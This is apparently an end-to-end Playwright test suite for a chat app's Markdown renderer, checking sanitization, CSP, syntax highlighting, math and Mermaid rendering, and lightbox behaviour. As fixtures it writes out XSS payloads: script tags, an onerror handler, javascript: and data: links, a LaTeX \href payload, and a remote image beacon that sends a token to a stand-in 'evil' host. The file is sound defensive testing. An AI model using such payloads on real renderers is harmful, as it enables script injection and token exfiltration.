import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import type { Browser } from "playwright";
import { launchE2EBrowser, withScenario } from "./helpers";

let browser: Browser;

beforeAll(async () => {
  browser = await launchE2EBrowser();
});

afterAll(async () => {
  await browser?.close();
});

describe("E2E: Markdown injection & exfiltration guard", () => {
  test("neutralizes raw HTML, script/javascript: payloads, and remote Markdown images", async () => {
    const externalRequests: string[] = [];
    const lazyMathOrMermaidRequests: string[] = [];

    await withScenario(
      browser,
      {
        viewport: { width: 1024, height: 700 },
        beforeNavigate(server, page) {
          page.on("request", (req) => {
            const url = req.url();
            if (!url.startsWith(server.url) && !url.startsWith("data:")) {
              externalRequests.push(url);
            }
            if (/\/assets\/(?:math|mermaid)-[A-Za-z0-9_-]+\.js$/.test(url)) {
              lazyMathOrMermaidRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_xss_guard",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  'Raw HTML: <script>window.__xssExecuted = true;</script><img src="https://evil.example.test/pixel.png" onerror="window.__xssExecuted = true">',
                  "",
                  "Remote image: ![exfil-tracker](https://evil.example.test/beacon.png?token=secret)",
                  "",
                  "Bad links: [js-link](javascript:window.__xssExecuted=true) and [data-link](data:text/html,<script>window.__xssExecuted=true</script>)",
                  "",
                  "Safe link: [Project Docs](https://docs.example.com/guide)",
                ].join("\n"),
              },
            ],
          });
        },
      },
      async ({ page }) => {
        const msgLocator = page.locator('[data-message-id="msg_xss_guard"]');
        await msgLocator.waitFor({ state: "visible", timeout: 15000 });
        await page.waitForTimeout(150);

        const audit = await page.evaluate(() => {
          const msg = document.querySelector<HTMLElement>('[data-message-id="msg_xss_guard"]');
          if (!msg) throw new Error("msg_xss_guard missing");

          const unsafeTags = msg.querySelectorAll("script, iframe, object, embed, img").length;
          const anchors = Array.from(msg.querySelectorAll<HTMLAnchorElement>("a")).map((a) => ({
            href: a.getAttribute("href") ?? "",
            rel: a.getAttribute("rel") ?? "",
            host: a.dataset.linkHost ?? "",
            inertImage: a.dataset.inertImage === "true",
            text: a.textContent ?? "",
          }));

          return {
            xssExecuted: Boolean((window as unknown as { __xssExecuted?: unknown }).__xssExecuted),
            unsafeTags,
            anchors,
            text: msg.textContent ?? "",
          };
        });

        expect(audit.xssExecuted).toBe(false);
        expect(audit.unsafeTags).toBe(0);
        expect(externalRequests).toEqual([]);
        expect(lazyMathOrMermaidRequests).toEqual([]);

        // No javascript: or data: links may survive sanitization
        const dangerousLinks = audit.anchors.filter(
          (a) =>
            a.href.toLowerCase().startsWith("javascript:") ||
            a.href.toLowerCase().startsWith("data:"),
        );
        expect(dangerousLinks).toEqual([]);

        // Remote Markdown image must render as an inert placeholder/link with visible host
        const inertImage = audit.anchors.find((a) => a.inertImage);
        expect(inertImage).toBeDefined();
        expect(inertImage?.host).toBe("evil.example.test");
        expect(inertImage?.text).toContain("evil.example.test");

        // Safe link stays intact with strict rel and visible host
        const safeLink = audit.anchors.find((a) => a.href === "https://docs.example.com/guide");
        expect(safeLink).toBeDefined();
        expect(safeLink?.rel).toBe("noopener noreferrer nofollow");
        expect(safeLink?.text).toContain("docs.example.com");
      },
    );
  }, 30000);

  test("lazy-highlights fenced code & JSON artifacts, toggles wrap/collapse, and renders lists, callouts, and aligned tables", async () => {
    const externalRequests: string[] = [];
    const highlightChunkRequests: string[] = [];
    const tallSnippet = Array.from({ length: 45 }, (_, i) => `const line${i + 1} = ${i + 1};`).join(
      "\n",
    );

    await withScenario(
      browser,
      {
        viewport: { width: 390, height: 844 },
        async beforeNavigate(server, page) {
          page.on("request", (req) => {
            const url = req.url();
            if (!url.startsWith(server.url) && !url.startsWith("data:")) {
              externalRequests.push(url);
            }
            if (/\/assets\/highlight-[A-Za-z0-9_-]+\.js$/.test(url)) {
              highlightChunkRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          const jsonText = JSON.stringify({ service: "unharness", ok: true, count: 7 }, null, 2);
          const jsonArt = await server.simulator.createArtifact(main, {
            artifact_id: "art_status_json",
            kind: "json",
            title: "status.json",
            mime_type: "application/json",
            body: jsonText,
            inline_preview: jsonText,
          });

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_rich_md",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  "> [!NOTE]",
                  "> Lazy highlighting & callout check.",
                  "",
                  "- [ ] Unchecked task",
                  "- [x] Checked task",
                  "  1. Nested ordered step",
                  "",
                  "| ColumnAlpha | ColumnBeta | ColumnGamma | ColumnDelta | ColumnEpsilon |",
                  "| :--- | :---: | ---: | --- | --- |",
                  "| left | center | 42 | extra_wide_value_one | extra_wide_value_two |",
                  "",
                  "```ts",
                  tallSnippet,
                  "```",
                ].join("\n"),
              },
              { type: "artifact", artifact_id: jsonArt.artifact_id },
            ],
          });
        },
      },
      async ({ page }) => {
        const msg = page.locator('[data-message-id="msg_rich_md"]');
        await msg.waitFor({ state: "visible", timeout: 15000 });

        // Wait for lazy-loaded highlighter chunk to upgrade code block & JSON artifact preview.
        await msg.locator('code[data-highlighted="true"]').first().waitFor({
          state: "visible",
          timeout: 10000,
        });
        await page.locator('[data-artifact-kind="json"] code[data-highlighted="true"]').waitFor({
          state: "visible",
          timeout: 10000,
        });
        expect(highlightChunkRequests.length).toBeGreaterThanOrEqual(1);
        expect(externalRequests).toEqual([]);

        // Verify syntax tokens on fenced code block and JSON artifact preview.
        expect(
          await msg.locator('[data-code-lang="ts"] [data-token="keyword"]').count(),
        ).toBeGreaterThan(0);
        expect(
          await page.locator('[data-artifact-kind="json"] [data-token="property"]').count(),
        ).toBeGreaterThan(0);

        // Verify word-wrap toggle.
        const pre = msg.locator('[data-code-lang="ts"] pre');
        expect(await pre.getAttribute("data-code-wrapped")).toBe("false");
        await msg.locator('[data-testid="wrap-code-button"]').click();
        expect(await pre.getAttribute("data-code-wrapped")).toBe("true");

        // Verify tall code block (>40 lines) collapses by default and expands on click.
        expect(await pre.getAttribute("data-code-collapsed")).toBe("true");
        expect(await pre.textContent()).not.toContain("const line45 = 45;");
        await msg.locator('[data-testid="expand-code-button"]').click();
        expect(await pre.getAttribute("data-code-collapsed")).toBe("false");
        expect(await pre.textContent()).toContain("const line45 = 45;");

        // Verify callout, task list, nested ordered list, aligned table, CSV/TSV buttons, and mobile scroll fade.
        expect(await msg.locator('[data-callout="note"]').count()).toBe(1);
        expect(await msg.locator('[data-task-item="unchecked"]').count()).toBe(1);
        expect(await msg.locator('[data-task-item="checked"]').count()).toBe(1);
        expect(await msg.locator("ul ol li").count()).toBe(1);
        expect(await msg.locator('th[data-align="center"]').count()).toBe(1);
        expect(await msg.locator('td[data-align="right"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="copy-table-csv"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="copy-table-tsv"]').count()).toBe(1);
        expect(await msg.locator('[data-testid="table-scroll-fade"]').count()).toBe(1);
      },
    );
  }, 30000);

  test("lazy-renders LaTeX MathML and Mermaid Blob <img> diagrams with lightbox zoom/download, syntax fallback, and strict CSP", async () => {
    const externalRequests: string[] = [];
    const fontRequests: string[] = [];
    const mathChunkRequests: string[] = [];
    const mermaidChunkRequests: string[] = [];

    await withScenario(
      browser,
      {
        viewport: { width: 1024, height: 800 },
        async beforeNavigate(server, page) {
          await page.addInitScript(() => {
            const w = window as unknown as {
              __xssExecuted?: boolean;
              __cspViolations?: Array<{ directive: string; blockedURI: string }>;
            };
            w.__xssExecuted = false;
            w.__cspViolations = [];
            document.addEventListener("securitypolicyviolation", (event) => {
              w.__cspViolations?.push({
                directive: event.violatedDirective,
                blockedURI: event.blockedURI,
              });
            });
          });

          page.on("request", (req) => {
            const url = req.url();
            if (
              !url.startsWith(server.url) &&
              !url.startsWith("data:") &&
              !url.startsWith("blob:")
            ) {
              externalRequests.push(url);
            }
            if (/\.(?:woff2?|ttf|otf|eot)(?:\?|$)/i.test(url)) {
              fontRequests.push(url);
            }
            if (/\/assets\/math-[A-Za-z0-9_-]+\.js$/.test(url)) {
              mathChunkRequests.push(url);
            }
            if (/\/assets\/mermaid-[A-Za-z0-9_-]+\.js$/.test(url)) {
              mermaidChunkRequests.push(url);
            }
          });

          const main = server.hub.getSession("main");
          if (!main) throw new Error("main session missing");

          // Keep an active run so we can verify Esc on the lightbox never stops it.
          main.appendDurable("run.started", { run_id: "run_math_mermaid", trigger: "user" });

          const mdArtifactBody = "Pythagorean identity: $a^2 + b^2 = c^2$";
          const mdArt = await server.simulator.createArtifact(main, {
            artifact_id: "art_math_md",
            kind: "markdown",
            title: "formula.md",
            mime_type: "text/markdown",
            body: mdArtifactBody,
            inline_preview: mdArtifactBody,
          });

          server.simulator.appendDurable(main, "message.created", {
            message_id: "msg_math_mermaid",
            role: "assistant",
            origin: "user",
            parts: [
              {
                type: "text",
                text: [
                  "Inline math $E = mc^2$ costs $5 and $10.",
                  "",
                  "$$",
                  "\\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}",
                  "$$",
                  "",
                  "Untrusted math: $\\href{javascript:window.__xssExecuted=true}{x}$ and $<script>window.__xssExecuted=true</script>$",
                  "",
                  "```mermaid",
                  "graph TD",
                  "  A[Client] --> B[Backend]",
                  "```",
                  "",
                  "```mermaid",
                  "graph TD",
                  "  A --> --> [broken",
                  "```",
                ].join("\n"),
              },
              { type: "artifact", artifact_id: mdArt.artifact_id },
            ],
          });
        },
      },
      async ({ page }) => {
        const msg = page.locator('[data-message-id="msg_math_mermaid"]');
        await msg.waitFor({ state: "visible", timeout: 15000 });

        // Wait for lazy MathML and Mermaid rendering to complete.
        await msg.locator('[data-math-block="true"] math').waitFor({
          state: "visible",
          timeout: 15000,
        });
        const diagramImg = msg.locator('img[data-mermaid-diagram="img"]');
        await diagramImg.waitFor({ state: "visible", timeout: 15000 });
        await msg.locator('[data-mermaid-fallback="true"]').waitFor({
          state: "visible",
          timeout: 15000,
        });

        expect(mathChunkRequests.length).toBeGreaterThanOrEqual(1);
        expect(mermaidChunkRequests.length).toBeGreaterThanOrEqual(1);
        expect(externalRequests).toEqual([]);
        expect(fontRequests).toEqual([]);

        const audit = await page.evaluate(() => {
          const w = window as unknown as {
            __xssExecuted?: boolean;
            __cspViolations?: Array<{ directive: string; blockedURI: string }>;
          };
          const row = document.querySelector<HTMLElement>('[data-message-id="msg_math_mermaid"]');
          if (!row) throw new Error("msg_math_mermaid missing");

          const img = row.querySelector<HTMLImageElement>('img[data-mermaid-diagram="img"]');
          const inlineMath = row.querySelectorAll('[data-math-inline="true"] math').length;
          const blockMath = row.querySelector('[data-math-block="true"] math');
          const artifactMath = row.querySelector(
            '[data-inline-artifact-preview="art_math_md"] math',
          );

          return {
            xssExecuted: Boolean(w.__xssExecuted),
            cspMeta:
              document
                .querySelector('meta[http-equiv="Content-Security-Policy"]')
                ?.getAttribute("content") ?? "",
            criticalCspViolations: (w.__cspViolations ?? []).filter(
              (v) => !v.directive.startsWith("style-src"),
            ),
            inlineMathCount: inlineMath,
            hasBlockDisplay: blockMath?.getAttribute("display") === "block",
            hasMfrac: Boolean(blockMath?.querySelector("mfrac")),
            hasMsqrt: Boolean(blockMath?.querySelector("msqrt")),
            hasArtifactMath: Boolean(artifactMath),
            inlineSvgs: row.querySelectorAll('svg:not([aria-hidden="true"])').length,
            offscreenContainers: document.querySelectorAll(".mermaid-offscreen").length,
            scripts: row.querySelectorAll("script").length,
            imgSrc: img?.getAttribute("src") ?? "",
            imgComplete: Boolean(img?.complete && img.naturalWidth > 0),
            fallbackText: row.querySelector('[data-mermaid-fallback="true"]')?.textContent ?? "",
            rowText: row.textContent ?? "",
          };
        });

        expect(audit.xssExecuted).toBe(false);
        expect(audit.cspMeta).toContain("script-src 'self'");
        expect(audit.cspMeta).toContain("style-src 'self'");
        expect(audit.cspMeta).toContain("img-src 'self' blob:");
        expect(audit.cspMeta).not.toContain("'unsafe-inline'");
        expect(audit.cspMeta).not.toContain("'unsafe-eval'");
        expect(audit.criticalCspViolations).toEqual([]);
        expect(audit.scripts).toBe(0);
        expect(audit.inlineSvgs).toBe(0);
        expect(audit.offscreenContainers).toBe(0);
        expect(audit.inlineMathCount).toBeGreaterThanOrEqual(1);
        expect(audit.hasBlockDisplay).toBe(true);
        expect(audit.hasMfrac).toBe(true);
        expect(audit.hasMsqrt).toBe(true);
        expect(audit.hasArtifactMath).toBe(true);
        expect(audit.rowText).toContain("costs $5 and $10.");
        expect(audit.imgSrc).toStartWith("blob:");
        expect(audit.imgComplete).toBe(true);
        expect(audit.fallbackText).toContain("A --> --> [broken");

        // Tap Mermaid diagram to open lightbox, verify zoom toggle, blob download, focus trap, and Esc close.
        await diagramImg.click();
        const lightbox = page.locator('[data-testid="mermaid-lightbox"]');
        await lightbox.waitFor({ state: "visible" });
        const media = lightbox.locator('img[data-lightbox-media="img"]');
        await media.waitFor({ state: "visible" });
        expect(await media.getAttribute("src")).toStartWith("blob:");
        expect(await media.getAttribute("data-zoomed")).toBe("false");

        for (let i = 0; i < 4; i += 1) {
          await page.keyboard.press("Tab");
          expect(
            await page.evaluate(() =>
              Boolean(
                document
                  .querySelector('[data-testid="mermaid-lightbox"]')
                  ?.contains(document.activeElement),
              ),
            ),
          ).toBe(true);
        }

        await page.locator('[data-testid="lightbox-zoom-toggle"]').click();
        expect(await media.getAttribute("data-zoomed")).toBe("true");
        // Reset back to fit before verifying 2-finger pinch-to-zoom and 1-finger pan.
        await page.locator('[data-testid="lightbox-zoom-toggle"]').click();
        expect(await media.getAttribute("data-zoomed")).toBe("false");

        const pinchAudit = await page.evaluate(() => {
          const stage = document.querySelector('[data-testid="lightbox-stage"]');
          if (!stage) throw new Error("lightbox-stage missing");
          const touchAction = getComputedStyle(stage).touchAction;
          const mkTouch = (id: number, x: number, y: number) =>
            new Touch({ identifier: id, target: stage, clientX: x, clientY: y });
          const startTouches = [mkTouch(1, 460, 400), mkTouch(2, 560, 400)];
          const startEvent = new TouchEvent("touchstart", {
            bubbles: true,
            cancelable: true,
            touches: startTouches,
            targetTouches: startTouches,
            changedTouches: startTouches,
          });
          stage.dispatchEvent(startEvent);
          const moveTouches = [mkTouch(1, 410, 400), mkTouch(2, 610, 400)];
          const moveEvent = new TouchEvent("touchmove", {
            bubbles: true,
            cancelable: true,
            touches: moveTouches,
            targetTouches: moveTouches,
            changedTouches: moveTouches,
          });
          stage.dispatchEvent(moveEvent);
          stage.dispatchEvent(
            new TouchEvent("touchend", {
              bubbles: true,
              cancelable: true,
              touches: [],
              targetTouches: [],
              changedTouches: moveTouches,
            }),
          );
          return {
            touchAction,
            startPrevented: startEvent.defaultPrevented,
            movePrevented: moveEvent.defaultPrevented,
          };
        });

        expect(pinchAudit.touchAction).toBe("none");
        expect(pinchAudit.startPrevented).toBe(true);
        expect(pinchAudit.movePrevented).toBe(true);

        await page.waitForFunction(
          () =>
            document
              .querySelector('[data-testid="mermaid-lightbox"] img[data-lightbox-media="img"]')
              ?.getAttribute("data-zoomed") === "true",
          { timeout: 3000 },
        );
        expect(Number(await media.getAttribute("data-zoom-scale"))).toBeGreaterThan(1.5);

        await page.evaluate(() => {
          const stage = document.querySelector('[data-testid="lightbox-stage"]');
          if (!stage) throw new Error("lightbox-stage missing");
          const mkTouch = (id: number, x: number, y: number) =>
            new Touch({ identifier: id, target: stage, clientX: x, clientY: y });
          const panStart = [mkTouch(3, 500, 400)];
          stage.dispatchEvent(
            new TouchEvent("touchstart", {
              bubbles: true,
              cancelable: true,
              touches: panStart,
              targetTouches: panStart,
              changedTouches: panStart,
            }),
          );
          const panMove = [mkTouch(3, 540, 430)];
          stage.dispatchEvent(
            new TouchEvent("touchmove", {
              bubbles: true,
              cancelable: true,
              touches: panMove,
              targetTouches: panMove,
              changedTouches: panMove,
            }),
          );
          stage.dispatchEvent(
            new TouchEvent("touchend", {
              bubbles: true,
              cancelable: true,
              touches: [],
              targetTouches: [],
              changedTouches: panMove,
            }),
          );
        });

        expect(Math.abs(Number(await media.getAttribute("data-pan-x")))).toBeGreaterThan(10);

        const downloadLink = page.locator('[data-testid="lightbox-download"]');
        expect(await downloadLink.getAttribute("href")).toStartWith("blob:");
        expect(await downloadLink.getAttribute("download")).toBe("mermaid-diagram.svg");

        // Esc closes lightbox without stopping the active run.
        await page.keyboard.press("Escape");
        await lightbox.waitFor({ state: "detached" });
        expect(
          await page.locator('[data-testid="composer-action-button"]').getAttribute("data-action"),
        ).toBe("stop");
      },
    );
  }, 45000);
});
